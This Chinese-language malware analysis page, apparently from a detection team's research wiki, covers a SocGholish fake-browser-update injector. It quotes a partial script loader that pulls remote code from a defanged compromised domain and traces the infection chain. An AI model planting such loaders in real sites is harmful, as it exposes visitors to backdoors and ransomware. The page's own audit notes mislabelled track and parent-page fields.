---
title: "Web 2026-03 SocGholish（首次入库家族）水坑假浏览器更新注入脚本（262 字节 var ndsx 动态 <script> 劫持链实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Web
family: "SocGholish-FakeUpdates"
sha256: 8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b
first_seen: "2026-03-02"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\8f896f3f0b5f3341\\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["web_waterhole_script_injector", "compromised_legitimate_domain"]
coercion_mechanisms: ["fake_browser_update_overlay"]
evasion_techniques: ["async_dom_script_injection", "legit_subdomain_abuse"]
solvable_layers: ["HSDR", "page-tagger", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Web 2026-03 SocGholish（首次入库家族）水坑假浏览器更新注入脚本（262 字节 var ndsx 动态 <script> 劫持链实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b` |
| **归档 SHA-256（MalwareBazaar）** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b` |
| **原始文件名 / 类型** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js` / `js`（`262` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Web` / `SocGholish-FakeUpdates` |
| **首次捕获日期 / 情报标签** | `2026-03-02` / `js, socgholish` |
| **本地解包实样路径** | [8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/8f896f3f0b5f3341/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\8f896f3f0b5f3341\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js`) |
| **本地原始加密归档路径** | [8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip`) |
| **挂载父页面** | [[[APT] Turla水坑劫持政务网站弹出伪造Flash更新提示框诱导安装木马]] |

## 2. 实样深度逆向摘要

2026-03-02 实时捕获的 **全库首例 `SocGholish`（FakeUpdates / TA569）真实在野水坑注入实样**（仅 262 字节，`8f896f3f`）。作为全球规模最大的“假浏览器更新”初始访问代理（IAB），攻击者先入侵合法网站（如本例被控域名子域 `editions[.]seattlemysterylovers[.]com`），再向前端页面植入标志性的 **`var ndsx = true; ... v.createElement('script'); o.async=1; o.src='hxxps://editions[.]seattlemysterylovers[.]com/I8l9Jljr...'`** 极简异步加载器，实时向访问者渲染高仿真 Chrome/Edge/Firefox 紧急更新全屏提示页，诱导下载运行恶意 `.js`/`.zip` 进而接入勒索软件生态。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`js` / `262` 字节
- **提取网络指标（已去活）**：`hxxps://editions[.]seattlemysterylovers[.]com/I8l9JljrHk9H60cUFvxRBFHrRwRLqxNHRq4MU025DklN6wA=`
- 标志性 `var ndsx = true` 极简水坑特征：仅 262 字节无任何本地恶意文案，动态从被黑合法域加载假浏览器更新覆盖层。
- 同日随机高熵路径轮换：同期孪生 `2f9e5ea0` 指向同一主域的不同随机 Base64 路径，实证按访客指纹动态分流防沙箱。

## 4. 真实诱导与攻击链还原

正常用户浏览被入侵的合法新闻/社区网站 -> 触发 `var ndsx = true` 动态注入假“Chrome 浏览器急需安全更新”全屏覆盖页 -> 诱骗下载并双击运行 `Update.js` -> 通过 `wscript.exe` 植入 `SocGholish` 后门并转售勒索团伙。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`page-tagger` 与 `3B-Agent` 针对“非官方浏览器域名却渲染全屏 Chrome/Edge 更新按钮并诱导下载 `.js`/`.zip` 文件”的强视觉欺骗场景直接阻断；`HSDR` 拦截浏览器落地后通过 `wscript.exe` 运行的更新脚本。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, page-tagger, 3B-Agent` — 否：262 字节纯脚本无任何 UI 文本或密码框，SG 无输入面。
- **落盘二进制精确校验**：`SHA-256 = 8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/8f896f3f0b5f3341/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js)

**实证复核摘要**：实测为 262 字节水坑脚本注入器，经合法站点子域异步加载远程 JS，全部字节可读；样本不含任何权限或诱导弹窗 UI，应按 Web 假更新/加载链子轨重分类。

**本地磁盘实测证据锚点**：
- 262 字节纯文本 JS（printable_ratio=1.0，magic 对应 'var ndsx = true;'），IIFE 创建 async script 节点并前插 DOM，远程源为 hxxps://editions[.]seattlemysterylovers[.]com/I8l9…（长路径）。
- 无 UI 文本、无密码输入（has_pwd_input=false、ui_pwd_hits 为空），文件仅含脚本注入逻辑，不含权限或诱导弹窗构件。

**自查纠偏记录（较旧版报告修正项）**：
- MD 标题与标签称伪造 Chrome/Edge 紧急更新覆盖层，但 262 字节实样仅执行异步远程脚本注入，覆盖层 UI 不在本文件内。
- 样本无权限组件与密码框元素，归入“高危权限诱导”轨道与实测事实不符，应改归 Web 假更新/加载链子轨。
- MD 的 parent_page 指向 Turla 水坑文档，与标注家族 SocGholish-FakeUpdates 存在父链错配嫌疑。
- ground_truth 的 URL 抽取保留尾部 JS 残片（=');），属字符串抽取边界噪声。
<!-- CLAUDE_AUDIT_END -->
